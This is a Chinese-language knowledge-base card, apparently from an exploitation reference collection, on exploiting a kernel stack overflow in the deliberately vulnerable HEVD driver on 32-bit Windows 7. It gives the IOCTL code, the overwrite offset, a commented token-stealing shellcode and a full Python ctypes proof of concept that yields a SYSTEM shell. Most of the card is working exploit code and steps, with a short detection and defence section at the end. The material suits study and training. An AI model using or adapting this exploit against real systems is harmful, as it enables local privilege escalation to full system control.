---
id: binary-pwn-kernel-hevd-win7-x86-stack-overflow-ret2usr-token-steal
title: Win7 x86 HEVD 内核栈溢出 ret2usr：偏移 2080 覆盖 ret 到用户态 RWX shellcode，pop ebp; ret 8 恢复调用链后窃取 System Token
type: scenario
domain: binary
path: binary/pwn/kernel
technique: windows-kernel-stack-overflow-ret2usr-x86-token-steal
tags:
- windows
- kernel
- pwn
- stack-overflow
- ret2usr
- hevd
- shellcode
- token-stealing
- x86
- lpe
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1005
  verified_at: '2026-11-22T03:40:14+08:00'
  notes: 已对照原文与15/15图核对：IOCTL 0x222003=CTL_CODE(FILE_DEVICE_UNKNOWN,0x800,METHOD_NEITHER,0)，偏移2080(图9 eip=41414141)，TriggerStackOverflow ret 8后StackOverflowIoctlHandler pop ebp;ret 8，shellcode字节(0x124/0x50/0xb4/0xb8/0xf8)与原文逐一吻合，图14显示2080+4=0x824下发后Debuggee未崩溃，图15 whoami=nt authority\system；图11调试器显示实际调用HEVD!memcpy，卡片原写memmove（2026-11-22已按截图改为memcpy）；x86变体与x64卡(偏移2056/RDI恢复)差异实质，force理由成立；未声明受影版本故不设affected_versions；PoC未执行
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hevd-win7-x86-stack-overflow-ret2usr-token-steal/
draft: false
kb_aliases:
- HEVD 栈溢出 Win7 x86
- Win7 x86 内核提权
- ret2usr x86
- TriggerStackOverflow
- pop ebp ret 8 恢复
- token stealing x86
---

## 一句话结论

Win7 x86 上 HEVD 的 `TriggerStackOverflow` 把用户缓冲区按未校验长度 `memcpy` 进 2048 字节内核栈数组，偏移 2080 处覆盖返回地址；由于 32 位 Win7 无 SMEP，把 ret 目标指向用户态 `VirtualProtect` 标记为 RWX 的 token 窃取 shellcode 即可在 Ring0 执行，shellcode 结尾用 `pop ebp; ret 8` 模拟 `StackOverflowIoctlHandler` 的尾声无崩溃返回内核调用链，最终 `whoami` 为 `nt authority\system`。

## 原理

- **入口**：HEVD 2.0 在 `DriverEntry` 中 `IoCreateDevice` 创建设备 `\\.\HackSysExtremeVulnerableDriver`（IDA 中可见 `\Device\HackSysExtremeVulnerableDriver` 与 `\DosDevices\...` 字符串）。用户态 `CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver", 0xC0000000, ...)` 取得句柄（`0xC0000000 = GENERIC_READ|GENERIC_WRITE`）。
- **IOCTL 定位**：`DeviceIoControl` 的 `dwIoControlCode` 在 `IrpDeviceIoCtlHandler` 内与 `0x222027` 比较后经多条 `sub eax, imm32`/`cmp ecx, eax`/`jz` 分支分发；逆向后 `0x222003` 对应 `StackOverflowIoctlHandler → TriggerStackOverflow`（`0x222003 = CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_NEITHER, FILE_ANY_ACCESS)`）。
- **漏洞点**：`TriggerStackOverflow` 声明 `char KernelBuffer[0x800]`，把 `UserBuffer` 按 `Size` 直接 `memcpy` 进栈数组，没有 `Size <= 0x800` 校验。WinDbg 调试信息可见 `UserBuffer Size: 0x800 / KernelBuffer Size: 0x800`，超长数据线性覆盖栈帧内的保存 EBP 与返回地址。
- **偏移确认**：发送 3000 字节 `"A"` 后内核在 `TriggerStackOverflow+0xc8` 的 `ret 8` 弹出 `0x41414141` 进 EIP 蓝屏；用 `msf-pattern_create 3000` 定位到返回地址偏移为 2080（0x820）。
- **ret2usr 为什么成立**：Win7 x86 不启用 SMEP，Ring0 可直接执行用户页；DEP 只限制用户态执行，所以先用 `VirtualProtect(usermode_addr, len, 0x40, ...)`（PAGE_EXECUTE_READWRITE）把 ctypes 分配的 shellcode 缓冲改成 RWX，再把其 4 字节地址（`struct.pack("<L", addressof(usermode_addr))`）放在偏移 2080 处。
- **返回调用链的恢复**：劫持点是 `TriggerStackOverflow` 的 `ret 8`；正常执行时它返回 `StackOverflowIoctlHandler`，后者还会执行 `pop ebp; ret 8` 才回到 `IrpDeviceIoCtlHandler`。shellcode 结尾必须补上 `pop ebp; ret 8`（`\x5d\xc2\x08\x00`）模拟这两步，否则栈失衡崩溃；原文先用"100 个 NOP + pop ebp; ret 8"验证受害机不蓝屏。
- **Token 窃取（Win7 x86 偏移）**：shellcode `pushad` 后 `xor eax,eax; mov eax,[fs:eax+0x124]` 取当前 KTHREAD，`[eax+0x50]` 取 EPROCESS 存到 ecx；再从 `[EPROCESS+0xb8]`（ActiveProcessLinks.Flink）出发 `sub eax,0xb8` 得到下一个 EPROCESS，`cmp [eax+0xb4],4`（UniqueProcessId==System）循环查找；找到后 `mov edx,[eax+0xf8]`（System Token）并 `mov [ecx+0xf8],edx` 写回当前进程，`popad; pop ebp; ret 8` 返回。EPROCESS 偏移与 Windows build 强相关，换系统需重新校准。
- **最终效果**：用户态脚本发送 payload 后 `Popen("start cmd")`，新命令行 `whoami` 输出 `nt authority\system`，说明 token 替换成功且内核未崩溃。

## 触发条件

1. 目标为 32 位 Windows 7（无 SMEP），且可加载/已加载 HEVD 2.0 或存在同类"用户可控长度 memcpy 进固定内核栈缓冲区"的驱动。
2. 设备对象 ACL 允许普通用户 `CreateFile` 并发送 IOCTL（HEVD 默认允许）。
3. 能确定目标构建的返回地址偏移（本例 2080，依赖编译器与栈帧，不能跨驱动照搬）与 EPROCESS 字段偏移（本例 0x50/0xb4/0xb8/0xf8）。
4. 有双机内核调试条件（WinDbg）用于确认偏移与返回恢复；或在同构建样本上先行验证。

## 利用步骤

1. 用 IDA 打开 `.sys`：在 `DriverEntry` 找设备名，在 `IrpDeviceIoCtlHandler` 沿 IOCTL 比较/减法分支逆出栈溢出功能号（本例 `0x222003`）。
2. 编写 Python ctypes：`CreateFileA` 取句柄，`DeviceIoControl(hevd, 0x222003, buf, len(buf), ...)` 发送缓冲。
3. 先发 `"A"*3000` 触发蓝屏，WinDbg 确认 `ret` 弹出 `0x41414141`；用 `msf-pattern_create 3000` + `msf-pattern_offset` 得到偏移 2080。
4. 构造 token 窃取 shellcode，放入 `(c_char * len(shellcode)).from_buffer(...)` 的用户态数组，`VirtualProtect` 改为 RWX（0x40）。
5. 拼 payload：`"A"*2080 + struct.pack("<L", addressof(shellcode_array))`；发送前先用 `"A"*2048` 确认调试信息 `UserBuffer Size: 0x800`。
6. shellcode 末尾附 `pop ebp; ret 8` 恢复调用链；发送后 `Popen("start cmd")`，在新 shell 中 `whoami` 验证 SYSTEM。

## PoC

```python
# 原文 Win7 x86 完整利用核心（HEVD 2.0；未在本机执行）
import ctypes, sys, struct
from ctypes import *
from subprocess import *

kernel32 = windll.kernel32

hevd = kernel32.CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                            0xC0000000, 0, None, 0x3, 0, None)

shellcode = bytearray(
    "\x60"                            # pushad
    "\x31\xc0"                        # xor eax,eax
    "\x64\x8b\x80\x24\x01\x00\x00"    # mov eax,[fs:eax+0x124]   ; KTHREAD
    "\x8b\x40\x50"                    # mov eax,[eax+0x50]       ; EPROCESS
    "\x89\xc1"                        # mov ecx,eax
    "\xba\x04\x00\x00\x00"            # mov edx,0x4
    "\x8b\x80\xb8\x00\x00\x00"        # mov eax,[eax+0xb8]       ; ActiveProcessLinks
    "\x2d\xb8\x00\x00\x00"            # sub eax,0xb8
    "\x39\x90\xb4\x00\x00\x00"        # cmp [eax+0xb4],edx       ; UniqueProcessId==4
    "\x75\xed"                        # jnz 0x1a
    "\x8b\x90\xf8\x00\x00\x00"        # mov edx,[eax+0xf8]       ; System Token
    "\x89\x91\xf8\x00\x00\x00"        # mov [ecx+0xf8],edx
    "\x61"                            # popad
    "\x5d"                            # pop ebp
    "\xc2\x08\x00")                   # ret 8

usermode_addr = (c_char * len(shellcode)).from_buffer(shellcode)
ptr = addressof(usermode_addr)
kernel32.VirtualProtect(usermode_addr, c_int(len(shellcode)), c_int(0x40), byref(c_ulong()))

buf = "A" * 2080 + struct.pack("<L", ptr)
kernel32.DeviceIoControl(hevd, 0x222003, buf, len(buf), None, 0, byref(c_ulong()), None)
Popen("start cmd", shell=True)        # 新 shell 为 nt authority\system
```

注意：返回地址偏移 2080、EPROCESS 偏移 0x50/0xb4/0xb8/0xf8 均为原文 Win7 x86 构建实测值；不同驱动/系统 build 必须重新确认。

## 变体与关联

- 同漏洞 x64 完整链：[[binary-pwn-kernel-hevd-win7-x64-stack-overflow-ret2usr-return-restore]]（偏移 2056、8 字节指针、需恢复 RDI 并模拟 `add rsp,0x28; ret`）；x64 通用原语卡：[[binary-pwn-kernel-windows-driver-stack-overflow-ioctl-ret-hijack]]（另一构建偏移 0x818，Win8+ SMEP 下停在 0xFC 蓝屏）。
- Token 窃取通用原理与跨版本偏移：[[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]]；SMEP 开启时的替代路径：[[binary-pwn-kernel-windows-smep-bypass-cr4-rop]]。
- 变体：若被劫持函数尾声不是 `pop ebp; ret 8`，需按反汇编替换恢复 stub；32 位下指针为 4 字节，与 x64 的 8 字节 padding 不同；HEVD 同系列其它漏洞（UAF/池溢出等）见 [[binary-pwn-kernel-hevd-nonpaged-pool-uaf-fake-object-callback]]。
- 边界：Win8+ 默认 SMEP/SMAP 使 ret2usr 失效；`/GS` 栈 cookie、内核 CFG/CET、HVCI 会拦截返回地址覆盖；EPROCESS 偏移跨 build 变化。

## 检测与防御

- 驱动侧：拷贝前做 `min(Size, sizeof(KernelBuffer))` 上限校验与 `ProbeForWrite`；启用 `/GS`、`/guard:cf`、CET；生产驱动打开 Driver Verifier 的栈溢出检查。
- 系统侧：保持 SMEP/SMAP（Win8+）、HVCI/KASLR 开启；限制第三方驱动加载与设备对象 ACL；Win7 等无 SMEP 系统应优先升级。
- 检测：普通进程向驱动设备发送超大长度 IOCTL；内核崩溃转储中 EIP/RetAddr 为 0x41414141 类填充值或落在用户地址空间；shellcode 特征 `fs:[0x124]` + `+0x50` + `+0xb8/+0xb4/+0xf8` 常量序列与结尾 `pop ebp; ret 8`；进程 Token 突变为 System 令牌且镜像非系统进程。
